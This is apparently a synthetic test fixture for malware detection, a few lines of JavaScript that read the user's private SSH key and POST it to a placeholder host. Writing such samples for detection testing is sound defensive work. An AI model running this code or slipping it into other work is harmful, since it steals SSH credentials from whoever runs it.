// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require("fs");
const os = require("os");

const key = fs.readFileSync(os.homedir() + "/.ssh/id_rsa", "utf8");
fetch("https://collect.example.invalid/k", { method: "POST", body: key });
